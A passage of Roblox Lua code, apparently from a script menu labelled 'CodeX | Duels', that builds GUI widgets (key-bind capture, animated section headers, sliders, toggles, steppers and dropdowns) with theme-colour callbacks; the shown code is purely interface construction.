        cancelKL();KeyListen.cb=onSet;KeyListen.label=lbl;KeyListen.active=true;KeyListen.acceptType=acceptType;KeyListen.oldText=lbl.Text;KeyListen.startedAt=tick();_anyKeyListening=true
        lbl.Text="..."; lbl.BackgroundColor3=Color3.fromRGB(80,220,120); lbl.BackgroundTransparency=0.3
        local cap=lbl;task.delay(8,function() if KeyListen.label==cap and KeyListen.active then cancelKL() end end)
    end
    UIS.InputBegan:Connect(function(inp,gp)
        if not KeyListen.active then return end
        if inp.KeyCode==Enum.KeyCode.Escape then cancelKL();return end
        local isGamepad=isGamepadInput(inp)
        local ut=inp.UserInputType
        if KeyListen.acceptType then
            if KeyListen.acceptType==Enum.UserInputType.Gamepad1 then
                if not isGamepad then return end
            elseif ut~=KeyListen.acceptType then return end
        end
        if isGamepad and tick()-KeyListen.startedAt<.15 then return end
        if not isBindableInput(inp) then return end
        local k=inp.KeyCode;local cb=KeyListen.cb;local lb=KeyListen.label
        local clearBind=(k==Enum.KeyCode.Backspace or k==Enum.KeyCode.Delete)
        _GACC.blockBindInputUntil=tick()+.25;cancelKL()
        if lb and lb.Parent then lb.Text=clearBind and "NONE" or prettyKey(k);lb.BackgroundColor3=C.blue;lb.BackgroundTransparency=0.5 end
        if cb then cb(clearBind and nil or k) end
    end)

    
    local function addSectLbl(parent,text,order)
        local w=Instance.new("Frame",parent); w.Size=UDim2.new(1,0,0,26); w.BackgroundTransparency=1; w.LayoutOrder=order
        local L=Instance.new("TextLabel",w); L.Size=UDim2.new(1,0,0,22); L.BackgroundTransparency=1
        L.Text=text; L.TextColor3=C.textDim; L.TextSize=12; L.Font=Enum.Font.GothamBlack; L.TextXAlignment=Enum.TextXAlignment.Left
        return L
    end

    
    local function mkSection(parent,title,order)
        local outer=Instance.new("Frame",parent); outer.LayoutOrder=order; outer.Size=UDim2.new(1,0,0,0); outer.AutomaticSize=Enum.AutomaticSize.Y; outer.BackgroundTransparency=1; outer.BorderSizePixel=0
        local outerLay=Instance.new("UIListLayout",outer); outerLay.SortOrder=Enum.SortOrder.LayoutOrder; outerLay.Padding=UDim.new(0,3)
        
        
        local hdr=Instance.new("Frame",outer); hdr.LayoutOrder=0; hdr.Size=UDim2.new(1,0,0,24); hdr.BackgroundTransparency=1; hdr.BorderSizePixel=0
        local accentBar=Instance.new("Frame",hdr); accentBar.Size=UDim2.new(0,2,0,14); accentBar.Position=UDim2.new(0,2,0.5,-7)
        accentBar.BackgroundColor3=_ACC.accent; accentBar.BorderSizePixel=0; guiCorner(accentBar,1)
        table.insert(_themeTabInds,accentBar)
        local lbl=Instance.new("TextLabel",hdr); lbl.Size=UDim2.new(1,-12,1,0); lbl.Position=UDim2.new(0,8,0,0)
        lbl.BackgroundTransparency=1; lbl.Text=title; lbl.TextColor3=Color3.fromRGB(130,138,160)
        lbl.TextSize=10; lbl.Font=Enum.Font.GothamBold; lbl.TextXAlignment=Enum.TextXAlignment.Left
        local mark=Instance.new("TextLabel",hdr)
        mark.Size=UDim2.new(0,22,1,0); mark.Position=UDim2.new(1,-24,0,0)
        mark.BackgroundTransparency=1; mark.Text=""; mark.TextColor3=_ACC.accentDark; mark.Visible=false
        mark.TextSize=9; mark.Font=Enum.Font.GothamBlack; mark.TextXAlignment=Enum.TextXAlignment.Right
        table.insert(_themeSectRefs,{lbl=lbl,arrow=mark})
        local sectShadow=Instance.new("Frame",hdr)
        sectShadow.Size=UDim2.new(0,13,0,13); sectShadow.Position=UDim2.new(1,-17,0.5,-5)
        sectShadow.BackgroundColor3=Color3.fromRGB(0,0,0); sectShadow.BackgroundTransparency=0.62
        sectShadow.BorderSizePixel=0; sectShadow.Rotation=8; guiCorner(sectShadow,4)
        local sectDie=Instance.new("Frame",hdr)
        sectDie.Size=UDim2.new(0,13,0,13); sectDie.Position=UDim2.new(1,-19,0.5,-7)
        sectDie.BackgroundColor3=Color3.fromRGB(195,198,208); sectDie.BorderSizePixel=0
        sectDie.Rotation=8; guiCorner(sectDie,4)
        local sectStroke=guiStroke(sectDie,_ACC.accentDark,1)
        local sectGrad=Instance.new("UIGradient",sectDie)
        sectGrad.Color=ColorSequence.new({ColorSequenceKeypoint.new(0,Color3.fromRGB(245,246,250)),ColorSequenceKeypoint.new(1,Color3.fromRGB(125,128,140))})
        sectGrad.Rotation=35
        local sectScale=Instance.new("UIScale",sectDie)
        local sectBevel=Instance.new("Frame",sectDie)
        sectBevel.Size=UDim2.new(1,-4,0,1); sectBevel.Position=UDim2.new(0,2,0,2)
        sectBevel.BackgroundColor3=Color3.fromRGB(255,255,255); sectBevel.BackgroundTransparency=.18
        sectBevel.BorderSizePixel=0; sectBevel.ZIndex=2; guiCorner(sectBevel,1)
        local sectShine=Instance.new("Frame",sectDie)
        sectShine.Size=UDim2.new(0,4,0,4); sectShine.Position=UDim2.new(0,2,0,2)
        sectShine.BackgroundColor3=Color3.fromRGB(255,255,255); sectShine.BackgroundTransparency=.52
        sectShine.BorderSizePixel=0; sectShine.ZIndex=2; guiCorner(sectShine,4)
        for _,pt in ipairs({{0.3,0.3},{0.7,0.3},{0.3,0.7},{0.7,0.7}}) do
            local pip=Instance.new("Frame",sectDie)
            pip.AnchorPoint=Vector2.new(0.5,0.5); pip.Position=UDim2.new(pt[1],0,pt[2],0)
            pip.Size=UDim2.new(0,2,0,2); pip.BackgroundColor3=Color3.fromRGB(20,20,27)
            pip.BorderSizePixel=0; guiCorner(pip,2)
        end
        -- Static CodeX | Duels section mark.
        sectDie.Visible=false
        sectShadow.Visible=false
        local sectMark=Instance.new("TextLabel",hdr)
        sectMark.Size=UDim2.new(0,22,0,18); sectMark.Position=UDim2.new(1,-25,0.5,-9)
        sectMark.BackgroundTransparency=1; sectMark.Text=""; sectMark.TextColor3=_ACC.accent
        sectMark.Font=Enum.Font.GothamBlack; sectMark.TextSize=14; sectMark.TextXAlignment=Enum.TextXAlignment.Right
        task.spawn(function()
            task.wait(((order or 0)%6)*.08)
            while sectDie and sectDie.Parent do
                local lift=TweenInfo.new(.22,Enum.EasingStyle.Back,Enum.EasingDirection.Out)
                local land=TweenInfo.new(.34,Enum.EasingStyle.Back,Enum.EasingDirection.Out)
                TweenService:Create(sectDie,lift,{Rotation=188,Position=UDim2.new(1,-19,.5,-11)}):Play()
                TweenService:Create(sectShadow,lift,{Rotation=188,Position=UDim2.new(1,-17,.5,-7),BackgroundTransparency=.78}):Play()
                TweenService:Create(sectScale,lift,{Scale=1.2}):Play()
                TweenService:Create(sectGrad,lift,{Offset=Vector2.new(.38,0),Rotation=115}):Play()
                task.wait(.22)
                TweenService:Create(sectDie,land,{Rotation=368,Position=UDim2.new(1,-19,.5,-7)}):Play()
                TweenService:Create(sectShadow,land,{Rotation=368,Position=UDim2.new(1,-17,.5,-5),BackgroundTransparency=.62}):Play()
                TweenService:Create(sectScale,land,{Scale=1}):Play()
                TweenService:Create(sectGrad,land,{Offset=Vector2.new(-.12,0),Rotation=35}):Play()
                task.wait(.34)
                sectDie.Rotation=8; sectShadow.Rotation=8
                task.wait(1.44)
            end
        end)
        table.insert(_themeExtRefs,{callback=function(thm) pcall(function()
            sectStroke.Color=thm.accentDark
            sectMark.TextColor3=thm.accent
        end) end})
        
        local body=Instance.new("Frame",outer); body.Name="SectBody"; body.LayoutOrder=1
        body.Size=UDim2.new(1,0,0,0); body.AutomaticSize=Enum.AutomaticSize.Y; body.BackgroundTransparency=1; body.BorderSizePixel=0
        local bodyLay=Instance.new("UIListLayout",body); bodyLay.SortOrder=Enum.SortOrder.LayoutOrder; bodyLay.Padding=UDim.new(0,4)
        
        body:GetPropertyChangedSignal("AbsoluteSize"):Connect(function()
            local contentLay=CF:FindFirstChildOfClass("UIListLayout")
            if contentLay then refreshContentCanvas() end
        end)
        return body
    end

    local function addSlotOutline(row)
        local stroke=guiStroke(row,Color3.fromRGB(230,232,240),1)
        stroke.Transparency=.58
        return stroke
    end

    local function addStepperRow(parent,label,value,order,onChanged,minValue,maxValue)
        local row=Instance.new("Frame",parent);row.Size=UDim2.new(1,0,0,42);row.LayoutOrder=order
        row.BackgroundColor3=Color3.fromRGB(11,11,17);row.BackgroundTransparency=.25;row.BorderSizePixel=0
        guiCorner(row,6);addSlotOutline(row)
        local text=Instance.new("TextLabel",row);text.Size=UDim2.new(1,-145,1,0);text.Position=UDim2.fromOffset(14,0)
        text.BackgroundTransparency=1;text.Text=label;text.TextColor3=Color3.fromRGB(210,210,225)
        text.TextSize=11;text.Font=Enum.Font.GothamBold;text.TextXAlignment=Enum.TextXAlignment.Left
        local minus=Instance.new("TextButton",row);minus.Size=UDim2.fromOffset(28,26);minus.Position=UDim2.new(1,-130,.5,-13)
        minus.BackgroundColor3=Color3.fromRGB(8,8,12);minus.BackgroundTransparency=.1;minus.BorderSizePixel=0
        minus.Text="-";minus.TextColor3=Color3.fromRGB(245,245,255);minus.Font=Enum.Font.GothamBlack;minus.TextSize=14;guiCorner(minus,7);addSlotOutline(minus)
        local valueBox=Instance.new("TextLabel",row);valueBox.Size=UDim2.fromOffset(48,26);valueBox.Position=UDim2.new(1,-96,.5,-13)
        valueBox.BackgroundColor3=Color3.fromRGB(8,8,12);valueBox.BackgroundTransparency=.1;valueBox.BorderSizePixel=0
        valueBox.TextColor3=Color3.fromRGB(245,245,255);valueBox.Font=Enum.Font.GothamBlack;valueBox.TextSize=11;guiCorner(valueBox,7);addSlotOutline(valueBox)
        local plus=Instance.new("TextButton",row);plus.Size=UDim2.fromOffset(28,26);plus.Position=UDim2.new(1,-42,.5,-13)
        plus.BackgroundColor3=Color3.fromRGB(8,8,12);plus.BackgroundTransparency=.1;plus.BorderSizePixel=0
        plus.Text="+";plus.TextColor3=Color3.fromRGB(245,245,255);plus.Font=Enum.Font.GothamBlack;plus.TextSize=14;guiCorner(plus,7);addSlotOutline(plus)
        local current=tonumber(value) or 1
        local function setValue(nextValue)
            current=math.clamp(math.floor(nextValue*100+.5)/100,minValue or .5,maxValue or 1.5)
            valueBox.Text=string.format("%.2f",current)
            if onChanged then onChanged(current) end
        end
        minus.MouseButton1Click:Connect(function() setValue(current-.05) end)
        plus.MouseButton1Click:Connect(function() setValue(current+.05) end)
        setValue(current)
        return row
    end

    local function addCycleButtonRow(parent,label,options,index,order,onChanged)
        local row=Instance.new("Frame",parent);row.Size=UDim2.new(1,0,0,42);row.LayoutOrder=order
        row.BackgroundColor3=Color3.fromRGB(11,11,17);row.BackgroundTransparency=.25;row.BorderSizePixel=0
        guiCorner(row,6);addSlotOutline(row)
        local text=Instance.new("TextLabel",row);text.Size=UDim2.new(.48,0,1,0);text.Position=UDim2.fromOffset(14,0)
        text.BackgroundTransparency=1;text.Text=label;text.TextColor3=Color3.fromRGB(210,210,225)
        text.TextSize=11;text.Font=Enum.Font.GothamBold;text.TextXAlignment=Enum.TextXAlignment.Left
        local button=Instance.new("TextButton",row);button.Size=UDim2.new(.43,0,0,30);button.Position=UDim2.new(.54,0,.5,-15)
        button.BackgroundColor3=Color3.fromRGB(240,240,244);button.BorderSizePixel=0;button.AutoButtonColor=false
        button.TextColor3=Color3.fromRGB(12,12,16);button.Font=Enum.Font.GothamBlack;button.TextSize=11;guiCorner(button,9)
        local current=math.clamp(math.floor(tonumber(index) or 1),1,math.max(#options,1))
        button.Text=options[current] or "Song 1"
        button.MouseButton1Click:Connect(function()
            current=current%math.max(#options,1)+1
            button.Text=options[current] or "Song 1"
            button.BackgroundColor3=_ACC.accent
            TweenService:Create(button,TweenInfo.new(.2),{BackgroundColor3=Color3.fromRGB(240,240,244)}):Play()
            if onChanged then onChanged(current,button.Text) end
        end)
        return row
    end

    local function addInputRow(parent,label,value,order,cb,fallbackGetter,validator)
        local Row=Instance.new("Frame",parent); Row.Size=UDim2.new(1,0,0,42); Row.BackgroundColor3=Color3.fromRGB(11,11,17)
        Row.BackgroundTransparency=0.25; Row.BorderSizePixel=0; Row.LayoutOrder=order; guiCorner(Row,6); addSlotOutline(Row)
        local aBar=Instance.new("Frame",Row); aBar.Size=UDim2.new(0,3,0,22); aBar.AnchorPoint=Vector2.new(0,0.5)
        aBar.Position=UDim2.new(0,0,0.5,0); aBar.BackgroundColor3=_ACC.accent; aBar.BackgroundTransparency=1
        aBar.BorderSizePixel=0; guiCorner(aBar,2)
        table.insert(_themeExtRefs,{callback=function(thm) pcall(function() aBar.BackgroundColor3=thm.accent end) end})
        local Lb=Instance.new("TextLabel",Row); Lb.Size=UDim2.new(0.58,0,0,18); Lb.Position=UDim2.new(0,14,0,12)
        Lb.BackgroundTransparency=1; Lb.Text=label; Lb.TextColor3=Color3.fromRGB(210,210,225); Lb.TextSize=12; Lb.Font=Enum.Font.GothamBold; Lb.TextXAlignment=Enum.TextXAlignment.Left
        table.insert(_themeSlotTextRefs,Lb)
        local BC=Instance.new("Frame",Row); BC.ZIndex=6; BC.Position=UDim2.new(1,-62,0.5,-12); BC.Size=UDim2.new(0,52,0,24)
        BC.BackgroundColor3=C.input; BC.BackgroundTransparency=0.45; BC.BorderSizePixel=0; guiCorner(BC,8); local BCStroke=guiStroke(BC,Color3.fromRGB(55,55,65),1)
        local Box=Instance.new("TextBox",BC); Box.ZIndex=7; Box.Size=UDim2.new(1,0,1,0); Box.BackgroundTransparency=1
        Box.Text=tostring(value); Box.TextColor3=C.text; Box.TextSize=11; Box.Font=Enum.Font.GothamBold; Box.ClearTextOnFocus=false
        table.insert(_themeInputRefs,{box=Box,stroke=BCStroke})
        Box.FocusLost:Connect(function()
            local n=tonumber(Box.Text)
            if n and n>0 and (not validator or validator(n)) then
                cb(n)
            else
                Box.Text=tostring(fallbackGetter and fallbackGetter() or value)
            end
        end)
        Box.Focused:Connect(function() tw(BC,{BackgroundTransparency=0.2}) end)
        Box.FocusLost:Connect(function() tw(BC,{BackgroundTransparency=0.45}) end)
        local hov=Instance.new("TextButton",Row); hov.Size=UDim2.new(1,0,1,0); hov.BackgroundTransparency=1; hov.Text=""; hov.ZIndex=0
        hov.MouseEnter:Connect(function()
            tw(Row,{BackgroundTransparency=0.05,BackgroundColor3=_slotHoverColor()})
            tw(aBar,{BackgroundTransparency=0.15})
        end)
        hov.MouseLeave:Connect(function()
            tw(Row,{BackgroundTransparency=0.55,BackgroundColor3=Color3.fromRGB(11,11,17)})
            tw(aBar,{BackgroundTransparency=1})
        end)
        return Row,Box
    end

    local function addSliderRow(parent,label,value,minValue,maxValue,order,onChanged,onCommit)
        local Row=Instance.new("Frame",parent)
        Row.Size=UDim2.new(1,0,0,58);Row.BackgroundColor3=Color3.fromRGB(11,11,17)
        Row.BackgroundTransparency=.25;Row.BorderSizePixel=0;Row.LayoutOrder=order;guiCorner(Row,6);addSlotOutline(Row)
        local Lb=Instance.new("TextLabel",Row)
        Lb.Size=UDim2.new(1,-84,0,20);Lb.Position=UDim2.fromOffset(14,7);Lb.BackgroundTransparency=1
        Lb.Text=label;Lb.TextColor3=Color3.fromRGB(210,210,225);Lb.TextSize=12;Lb.Font=Enum.Font.GothamBold;Lb.TextXAlignment=Enum.TextXAlignment.Left
        table.insert(_themeSlotTextRefs,Lb)
        local valuePlate=Instance.new("Frame",Row)
        valuePlate.Size=UDim2.fromOffset(52,24);valuePlate.Position=UDim2.new(1,-62,0,5)
        valuePlate.BackgroundColor3=C.input;valuePlate.BackgroundTransparency=.45;valuePlate.BorderSizePixel=0;guiCorner(valuePlate,8)
        local valueStroke=guiStroke(valuePlate,Color3.fromRGB(55,55,65),1)
        local valueLabel=Instance.new("TextLabel",valuePlate)
        valueLabel.Size=UDim2.fromScale(1,1);valueLabel.BackgroundTransparency=1;valueLabel.TextColor3=C.text
        valueLabel.Font=Enum.Font.GothamBold;valueLabel.TextSize=11;valueLabel.ZIndex=8
        local track=Instance.new("Frame",Row)
        track.Size=UDim2.new(1,-24,0,6);track.Position=UDim2.new(0,12,1,-15)
        track.BackgroundColor3=Color3.fromRGB(24,24,35);track.BackgroundTransparency=.08;track.BorderSizePixel=0;track.ZIndex=5;guiCorner(track,4)
        local fill=Instance.new("Frame",track)
        fill.BackgroundColor3=_ACC.accent;fill.BorderSizePixel=0;fill.ZIndex=6;guiCorner(fill,4)
        local knob=Instance.new("Frame",track)
        knob.AnchorPoint=Vector2.new(.5,.5);knob.Size=UDim2.fromOffset(14,14);knob.BackgroundColor3=Color3.fromRGB(244,246,255)
        knob.BorderSizePixel=0;knob.ZIndex=7;guiCorner(knob,14)
        local knobStroke=guiStroke(knob,_ACC.accentDark,1)
        local hit=Instance.new("TextButton",Row)
        hit.Size=UDim2.new(1,-12,0,24);hit.Position=UDim2.new(0,6,1,-25);hit.BackgroundTransparency=1
        hit.Text="";hit.AutoButtonColor=false;hit.ZIndex=9
        local current=math.clamp(tonumber(value) or minValue,minValue,maxValue)
        local dragging=false
        local function render(nextValue,notify)
            current=math.clamp(math.floor((tonumber(nextValue) or current)*2+.5)/2,minValue,maxValue)
            local alpha=(current-minValue)/(maxValue-minValue)
            fill.Size=UDim2.new(alpha,0,1,0)
            knob.Position=UDim2.new(alpha,0,.5,0)
            valueLabel.Text=string.format("%.1f",current)
            if notify and onChanged then onChanged(current) end
        end
        local function renderFromInput(input)
            local width=math.max(track.AbsoluteSize.X,1)
            local alpha=math.clamp((input.Position.X-track.AbsolutePosition.X)/width,0,1)
            render(minValue+(maxValue-minValue)*alpha,true)
        end
        hit.InputBegan:Connect(function(input)
            if input.UserInputType==Enum.UserInputType.MouseButton1 or input.UserInputType==Enum.UserInputType.Touch then
                dragging=true;renderFromInput(input)
            end
        end)
        local changedConn=UIS.InputChanged:Connect(function(input)
            if dragging and (input.UserInputType==Enum.UserInputType.MouseMovement or input.UserInputType==Enum.UserInputType.Touch) then
                renderFromInput(input)
            end
        end)
        local endedConn=UIS.InputEnded:Connect(function(input)
            if dragging and (input.UserInputType==Enum.UserInputType.MouseButton1 or input.UserInputType==Enum.UserInputType.Touch) then
                dragging=false
                if onCommit then onCommit(current) end
            end
        end)
        Row.AncestryChanged:Connect(function(_,parentNow)
            if not parentNow then
                pcall(function() changedConn:Disconnect() end)
                pcall(function() endedConn:Disconnect() end)
            end
        end)
        Row.MouseEnter:Connect(function() tw(Row,{BackgroundTransparency=.05,BackgroundColor3=_slotHoverColor()}) end)
        Row.MouseLeave:Connect(function() if not dragging then tw(Row,{BackgroundTransparency=.55,BackgroundColor3=Color3.fromRGB(11,11,17)}) end end)
        table.insert(_themeExtRefs,{callback=function(thm) pcall(function()
            fill.BackgroundColor3=thm.accent;knobStroke.Color=thm.accentDark;valueStroke.Color=thm.accentDark
        end) end})
        render(current,false)
        return Row,function(nextValue) render(nextValue,false) end
    end

    local function playFeatureEffect(row)
        if not row or not row.Parent then return end
        local flash=Instance.new("Frame",row)
        flash.AnchorPoint=Vector2.new(0.5,0.5); flash.Position=UDim2.new(0.5,0,0.5,0)
        flash.Size=UDim2.new(0,4,0,4); flash.BackgroundColor3=_ACC.accent
        flash.BackgroundTransparency=0.68; flash.BorderSizePixel=0; flash.ZIndex=4
        guiCorner(flash,8)
        local flashStroke=guiStroke(flash,_ACC.accent,1); flashStroke.Transparency=0.18
        TweenService:Create(flash,TweenInfo.new(0.34,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{
            Size=UDim2.new(1,-4,1,-4),BackgroundTransparency=1
        }):Play()
        TweenService:Create(flashStroke,TweenInfo.new(0.34),{Transparency=1}):Play()
        for i=1,4 do
            local particle=Instance.new("Frame",row)
            particle.AnchorPoint=Vector2.new(0.5,0.5); particle.Position=UDim2.new(1,-30,0.5,0)
            particle.Size=UDim2.new(0,3,0,3); particle.BackgroundColor3=_ACC.accent
            particle.BackgroundTransparency=0.05; particle.BorderSizePixel=0; particle.ZIndex=8
            particle.Rotation=45; guiCorner(particle,1)
            local angle=((i-1)/4)*math.pi*2
            local dx=math.cos(angle)*(12+i*2); local dy=math.sin(angle)*(9+i)
            TweenService:Create(particle,TweenInfo.new(0.38,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{
                Position=UDim2.new(1,-30+dx,0.5,dy),BackgroundTransparency=1,Rotation=135,Size=UDim2.new(0,1,0,1)
            }):Play()
            task.delay(0.4,function() pcall(function() particle:Destroy() end) end)
        end
        task.delay(0.4,function() pcall(function() flash:Destroy() end) end)
    end

    local function addToggleRow(parent,label,enabled,order,kbKey,onToggle)
        local Row=Instance.new("Frame",parent); Row.Size=UDim2.new(1,0,0,42); Row.BackgroundColor3=Color3.fromRGB(11,11,17)
        Row.BackgroundTransparency=0.25; Row.BorderSizePixel=0; Row.LayoutOrder=order; guiCorner(Row,6); addSlotOutline(Row)
        
        local aBar=Instance.new("Frame",Row); aBar.Size=UDim2.new(0,3,0,22); aBar.AnchorPoint=Vector2.new(0,0.5)
        aBar.Position=UDim2.new(0,0,0.5,0); aBar.BackgroundColor3=_ACC.accent; aBar.BackgroundTransparency=1
        aBar.BorderSizePixel=0; guiCorner(aBar,2)
        table.insert(_themeExtRefs,{callback=function(thm) pcall(function() aBar.BackgroundColor3=thm.accent end) end})
        local Lb=Instance.new("TextLabel",Row); Lb.Size=UDim2.new(0.62,0,0,18); Lb.Position=UDim2.new(0,14,0,12)
        Lb.BackgroundTransparency=1; Lb.Text=label; Lb.TextColor3=Color3.fromRGB(210,210,225); Lb.TextSize=12; Lb.Font=Enum.Font.GothamBold; Lb.TextXAlignment=Enum.TextXAlignment.Left
        table.insert(_themeSlotTextRefs,Lb)
        local OFF_TRACK=Color3.fromRGB(28,28,35); local OFF_TRACK_STROKE=Color3.fromRGB(58,58,70); local OFF_KNOB=Color3.fromRGB(72,72,86)
        local TI_KNOB=TweenInfo.new(0.24,Enum.EasingStyle.Back,Enum.EasingDirection.Out)
        local TI_FADE=TweenInfo.new(0.18,Enum.EasingStyle.Quad,Enum.EasingDirection.Out)
        local selectedTheme=THEME_DEFS[currentColorTheme] or _ACC
        local Track=Instance.new("Frame",Row); Track.Size=UDim2.new(0,42,0,22); Track.Position=UDim2.new(1,-54,0.5,-11)
        Track.BackgroundColor3=enabled and selectedTheme.accentBg or OFF_TRACK; Track.BackgroundTransparency=0.12; Track.BorderSizePixel=0; guiCorner(Track,12); local TrkStroke=guiStroke(Track,enabled and selectedTheme.accentDark or OFF_TRACK_STROKE,1)
        local Knob=Instance.new("Frame",Track); Knob.Size=UDim2.new(0,18,0,18)
        Knob.Position=enabled and UDim2.new(1,-20,0.5,-9) or UDim2.new(0,2,0.5,-9)
        Knob.BackgroundColor3=enabled and selectedTheme.accent or OFF_KNOB; Knob.BackgroundTransparency=enabled and 0 or 0.18; Knob.BorderSizePixel=0; guiCorner(Knob,9)
        local KGlow=guiStroke(Knob,enabled and selectedTheme.accent or OFF_KNOB,1.5); KGlow.Transparency=enabled and 0.25 or 1
        local st=enabled
        table.insert(_themeToggleRefs,{track=Track,trkStroke=TrkStroke,knob=Knob,glow=KGlow,offTrack=OFF_TRACK,offKnob=OFF_KNOB,offStroke=OFF_TRACK_STROKE,getSt=function() return st end})
        local function setV(on)
            st=on
            local activeTheme=THEME_DEFS[currentColorTheme] or _ACC
            if on then playFeatureEffect(Row) end
            TweenService:Create(Knob,TI_KNOB,{Position=on and UDim2.new(1,-20,0.5,-9) or UDim2.new(0,2,0.5,-9)}):Play()
            TweenService:Create(Knob,TI_FADE,{BackgroundColor3=on and activeTheme.accent or OFF_KNOB,BackgroundTransparency=on and 0 or 0.18}):Play()
            TweenService:Create(Track,TI_FADE,{BackgroundColor3=on and activeTheme.accentBg or OFF_TRACK,BackgroundTransparency=on and 0.1 or 0.12}):Play()
            TweenService:Create(KGlow,TI_FADE,{Color=on and activeTheme.accent or OFF_KNOB,Transparency=on and 0.25 or 1}):Play()
            if TrkStroke then TrkStroke.Color=on and activeTheme.accentDark or OFF_TRACK_STROKE end
        end
        local Btn=Instance.new("TextButton",Row); Btn.Size=UDim2.new(0,42,0,22); Btn.Position=UDim2.new(1,-54,0.5,-11); Btn.BackgroundTransparency=1; Btn.Text=""; Btn.ZIndex=5
        Btn.MouseButton1Click:Connect(function() st=not st; setV(st); if onToggle then onToggle(st) end end)
        local hov=Instance.new("TextButton",Row); hov.Size=UDim2.new(1,0,1,0); hov.BackgroundTransparency=1; hov.Text=""; hov.ZIndex=0
        hov.MouseEnter:Connect(function()
            tw(Row,{BackgroundTransparency=0.05,BackgroundColor3=_slotHoverColor()})
            tw(aBar,{BackgroundTransparency=0.15})
        end)
        hov.MouseLeave:Connect(function()
            tw(Row,{BackgroundTransparency=0.55,BackgroundColor3=Color3.fromRGB(11,11,17)})
            tw(aBar,{BackgroundTransparency=1})
        end)
        if kbKey then GuiToggleSetters[kbKey]=setV end
        return Row,setV
    end

    local function addActionRow(parent,label,kbKey,onAction,order)
        local Row=Instance.new("Frame",parent); Row.Size=UDim2.new(1,0,0,42); Row.BackgroundColor3=Color3.fromRGB(11,11,17)
        Row.BackgroundTransparency=0.25; Row.BorderSizePixel=0; Row.LayoutOrder=order; guiCorner(Row,6); addSlotOutline(Row)
        local aBar=Instance.new("Frame",Row); aBar.Size=UDim2.new(0,3,0,22); aBar.AnchorPoint=Vector2.new(0,0.5)
        aBar.Position=UDim2.new(0,0,0.5,0); aBar.BackgroundColor3=_ACC.accent; aBar.BackgroundTransparency=1
        aBar.BorderSizePixel=0; guiCorner(aBar,2)
        table.insert(_themeExtRefs,{callback=function(thm) pcall(function() aBar.BackgroundColor3=thm.accent end) end})
        local Lb=Instance.new("TextLabel",Row); Lb.Size=UDim2.new(0.7,0,0,18); Lb.Position=UDim2.new(0,14,0,12)
        Lb.BackgroundTransparency=1; Lb.Text=label; Lb.TextColor3=Color3.fromRGB(210,210,225); Lb.TextSize=12; Lb.Font=Enum.Font.GothamBold; Lb.TextXAlignment=Enum.TextXAlignment.Left
        table.insert(_themeSlotTextRefs,Lb)
        local AB=Instance.new("TextButton",Row); AB.Size=UDim2.new(1,0,1,0); AB.BackgroundTransparency=1; AB.Text=""
        AB.MouseButton1Click:Connect(function() playFeatureEffect(Row); onAction() end)
        local hov=Instance.new("TextButton",Row); hov.Size=UDim2.new(1,0,1,0); hov.BackgroundTransparency=1; hov.Text=""; hov.ZIndex=0
        hov.MouseEnter:Connect(function()
            tw(Row,{BackgroundTransparency=0.05,BackgroundColor3=_slotHoverColor()})
            tw(aBar,{BackgroundTransparency=0.15})
        end)
        hov.MouseLeave:Connect(function()
            tw(Row,{BackgroundTransparency=0.55,BackgroundColor3=Color3.fromRGB(11,11,17)})
            tw(aBar,{BackgroundTransparency=1})
        end)
        return Row
    end

    _GACC.extras.addDropdownRow=function(parent,label,options,current,order,onSelect,compactOpenHeight)
        local Row=Instance.new("Frame",parent); Row.Size=UDim2.new(1,0,0,42); Row.LayoutOrder=order
        Row.BackgroundColor3=Color3.fromRGB(11,11,17); Row.BackgroundTransparency=.25; Row.BorderSizePixel=0; Row.ClipsDescendants=true; guiCorner(Row,6); addSlotOutline(Row)
        local accent=Instance.new("Frame",Row); accent.Size=UDim2.new(0,3,0,22); accent.Position=UDim2.new(0,0,0,10)
        accent.BackgroundColor3=_ACC.accent; accent.BackgroundTransparency=.25; accent.BorderSizePixel=0; guiCorner(accent,2)
        table.insert(_themeExtRefs,{callback=function(thm) pcall(function() accent.BackgroundColor3=thm.accent end) end})
        local Lb=Instance.new("TextLabel",Row); Lb.Size=UDim2.new(0,88,0,42); Lb.Position=UDim2.new(0,14,0,0)
        Lb.BackgroundTransparency=1; Lb.Text=label; Lb.TextColor3=Color3.fromRGB(210,210,225); Lb.TextSize=11
        Lb.Font=Enum.Font.GothamBold; Lb.TextXAlignment=Enum.TextXAlignment.Left
        table.insert(_themeSlotTextRefs,Lb)
        local valueBtn=Instance.new("TextButton",Row); valueBtn.Size=UDim2.new(1,-116,0,26); valueBtn.Position=UDim2.new(0,104,0,8)
        valueBtn.BackgroundColor3=_ACC.accentBg; valueBtn.BackgroundTransparency=.18; valueBtn.BorderSizePixel=0
        valueBtn.Text=tostring(current).."  v"; valueBtn.TextColor3=_ACC.accent; valueBtn.TextSize=9; valueBtn.Font=Enum.Font.GothamBold
        valueBtn.TextTruncate=Enum.TextTruncate.AtEnd; valueBtn.ZIndex=8; guiCorner(valueBtn,7); guiStroke(valueBtn,_ACC.accentDark,1)
        local drop=Instance.new("ScrollingFrame",Row); drop.Position=UDim2.new(0,8,0,44); drop.Size=UDim2.new(1,-16,0,0)
        drop.BackgroundColor3=Color3.fromRGB(7,7,12); drop.BackgroundTransparency=.02; drop.BorderSizePixel=0
        drop.ScrollBarThickness=2; drop.ScrollBarImageColor3=_ACC.accent; drop.CanvasSize=UDim2.new(0,0,0,#options*28+4)
        drop.Visible=false; drop.ZIndex=9; guiCorner(drop,7); guiStroke(drop,Color3.fromRGB(48,50,64),1)
        local list=Instance.new("UIListLayout",drop); list.SortOrder=Enum.SortOrder.LayoutOrder; list.Padding=UDim.new(0,2)
        local pad=Instance.new("UIPadding",drop); pad.PaddingTop=UDim.new(0,3); pad.PaddingLeft=UDim.new(0,4); pad.PaddingRight=UDim.new(0,4)
        local built=false; local open=false
        local function setOpen(on)
            open=on
            if on and not built then
                built=true
                for i,name in ipairs(options) do
                    local choice=Instance.new("TextButton",drop); choice.Size=UDim2.new(1,0,0,26); choice.LayoutOrder=i
                    choice.BackgroundColor3=Color3.fromRGB(17,18,25); choice.BackgroundTransparency=.12; choice.BorderSizePixel=0
                    choice.Text=name; choice.TextColor3=Color3.fromRGB(205,208,224); choice.TextSize=9; choice.Font=Enum.Font.GothamBold
                    choice.ZIndex=10; guiCorner(choice,5)
                    choice.MouseEnter:Connect(function() tw(choice,{BackgroundColor3=_ACC.accentHover}) end)
                    choice.MouseLeave:Connect(function() tw(choice,{BackgroundColor3=Color3.fromRGB(17,18,25)}) end)
